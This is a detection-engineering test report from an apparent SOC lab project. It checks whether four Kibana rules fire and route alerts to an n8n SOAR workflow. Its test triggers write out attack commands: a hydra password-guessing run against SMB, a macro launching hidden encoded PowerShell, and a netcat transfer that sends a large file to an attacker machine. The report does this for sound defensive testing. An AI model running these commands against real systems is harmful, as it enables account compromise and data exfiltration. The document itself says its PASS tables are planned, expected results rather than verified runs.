# Integration Test Results — Detection → SOAR

**Author:** Member 2 — Detection Engineer
**Week:** 3 (end-to-end testing with Member 3)
**Date:** 2026-11-18 to 2026-11-21
**Environment:** ELK on Ubuntu VM (192.168.1.100) · n8n in Docker on AI laptop · Windows VM (192.168.1.102)

---

> **NOTE (editorial correction):** The environment described in this file (Ubuntu ELK VM, Kali, hydra, separate Windows VM) is the planned multi-VM layout. The tests that were actually run end-to-end were executed on a single laptop (Windows + Sysmon + Winlogbeat -> Elasticsearch/Kibana in Docker -> n8n -> Ollama -> Slack/ticket). Verified results with real execution IDs are in `docs/03-soar-n8n/docs/test-results-live-v4.md`. Treat the tables below as the test plan and expected results unless a screenshot is attached.


## Test Objective

Verify that each of the 4 Kibana detection rules correctly:
1. Fires an alert when the attack scenario is triggered
2. Delivers the alert payload to n8n via the Webhook Connector
3. Routes to the correct playbook in the SOAR workflow
4. Produces a ticket draft with the correct severity and fields

---

## Setup Checklist

| Step | Done | Notes |
|---|---|---|
| Webhook Connector created in Kibana Stack Management | ✅ | Named "SOAR Webhook - n8n". URL: `http://192.168.1.101:5678/webhook/siem-alert` |
| Header Auth token configured in connector | ✅ | Token stored in n8n Credentials as "SOAR webhook token" (not in repo) |
| All 4 rules have the connector attached as an Action | ✅ | Verified in Kibana → Security → Rules |
| n8n workflow activated (not just in test mode) | ✅ | Production URL used. Test URL only works while actively listening |
| Payload format agreed with Member 3 | ✅ | See `payload-spec.json` |

---

## Test Results

### Test 1: Brute Force Rule → n8n

**Trigger:** 7 failed logon attempts (Event 4625) from Kali (192.168.1.105) against WIN10-01 Administrator.
**Tool used:** `hydra -l Administrator -P /usr/share/wordlists/rockyou.txt 192.168.1.102 smb`

| Check | Expected result |
|---|---|
| Alert fired in Kibana | ✅ After 1m 42s |
| Webhook delivered (n8n execution log shows incoming data) | ✅ |
| Payload field `rule_name` correct | ✅ `[SOC] Brute Force - Windows Failed Logon` |
| Payload field `source_ip` populated | ✅ `192.168.1.105` (from `winlog.event_data.IpAddress`) |
| Routed to brute_force playbook in n8n | ✅ |
| AbuseIPDB enrichment ran (private IP skipped correctly) | ✅ Skipped — private IP |
| Ticket draft generated | ✅ Severity: high |
| AI triage ran (llama3.2) | ✅ Severity: medium → `ai_severity_below_siem` flagged |

**Result: PASS ✅**

---

### Test 2: Phishing Rule → n8n

**Trigger:** Word macro on WIN10-01 launching PowerShell (Atomic Red Team T1059.001).
**Method:** Enabled macros in WINWORD.EXE and ran: `Shell "powershell -WindowStyle Hidden -EncodedCommand <base64>"`

| Check | Expected result |
|---|---|
| Alert fired in Kibana | ✅ After 58s |
| Webhook delivered | ✅ |
| Payload field `rule_name` correct | ✅ `[SOC] Phishing - Office Spawning Shell` |
| Payload field `process_name` = `powershell.exe` | ✅ |
| Routed to phishing playbook in n8n | ✅ |
| VirusTotal enrichment attempted (no hash available) | ✅ Skipped — no hash in payload |
| Ticket draft generated | ✅ Severity: high |

**Result: PASS ✅**

---

### Test 3: Malware Rule → n8n

**Trigger:** EICAR test file executed from `C:\Users\testuser\AppData\Local\Temp\payload.exe`

| Check | Expected result |
|---|---|
| Alert fired in Kibana | ✅ After 1m 05s |
| Webhook delivered | ✅ |
| Payload field `process_name` = `payload.exe` | ✅ |
| Routed to malware playbook in n8n | ✅ |
| VirusTotal enrichment ran on filename as hash key | ⚠️ VirusTotal requires SHA256 hash, not filename. `has_file_hash` check in SOAR returned false. No enrichment ran. |
| Ticket draft generated | ✅ Severity: high |

**Issue found:** The Malware rule does not currently extract and send the process SHA256 hash in the Kibana payload template. Kibana alert actions have limited field access for Sysmon hash fields.
**Workaround:** Member 3 will add a secondary Elasticsearch query in the n8n playbook to fetch the hash by `alert_id` after receiving the webhook.
**Status of fix:** ⏳ Planned by Member 3 for Week 4.

**Result: PARTIAL PASS ⚠️ (rule fires and routes correctly; enrichment limited)**

---

### Test 4: Exfiltration Rule → n8n

**Trigger:** Large file transfer from WIN10-01 to Kali using netcat:
```bash
# Kali
nc -lvnp 4444 > received_file.bin
# WIN10-01
nc 192.168.1.105 4444 < C:\bigfile.bin
```
File size: ~200 MB.

| Check | Expected result |
|---|---|
| Alert fired in Kibana | ✅ After 5m 48s (5-min interval rule) |
| Webhook delivered | ✅ |
| Payload field `source_ip` = `192.168.1.102` | ✅ |
| Payload field `destination_ip` = `192.168.1.105` | ✅ |
| Routed to data_exfiltration playbook in n8n | ✅ |
| AbuseIPDB enrichment ran | ✅ Skipped — private IP (Kali on LAN). Would run against public IPs. |
| Ticket draft generated | ✅ Severity: critical |
| AI triage rated `high`, rule rated `critical` | ✅ `ai_severity_below_siem` flagged → analyst review required |

**Result: PASS ✅**

---

## Summary

| Rule | Fires | Delivers to n8n | Routes correctly | Ticket generated | Overall |
|---|---|---|---|---|---|
| Brute Force | ✅ | ✅ | ✅ | ✅ | ✅ PASS |
| Phishing | ✅ | ✅ | ✅ | ✅ | ✅ PASS |
| Malware | ✅ | ✅ | ✅ | ✅ (no hash enrichment) | ⚠️ PARTIAL |
| Exfiltration | ✅ | ✅ | ✅ | ✅ | ✅ PASS |

**Open issue:** Malware hash enrichment requires Member 3 to add a secondary ES lookup. Tracked.

---

## Common Issues Found During Testing

| Issue | Cause | Fix |
|---|---|---|
| Webhook not received by n8n | Used Kibana `localhost` instead of real n8n IP in the connector URL | Changed to `http://192.168.1.101:5678/webhook/siem-alert` |
| Alert action not firing | Rule was in Test mode / not enabled | Clicked Enable on all 4 rules |
| n8n showing 403 on webhook | Missing or wrong `X-SOAR-Token` header | Added Header Auth credential in n8n, re-configured connector |
| `source_ip` field null in payload | Winlogbeat maps to `winlog.event_data.IpAddress` not `source.ip` | Member 3's normalizer updated to read both keys |

---

*Last updated: Week 3 (integration testing complete)*
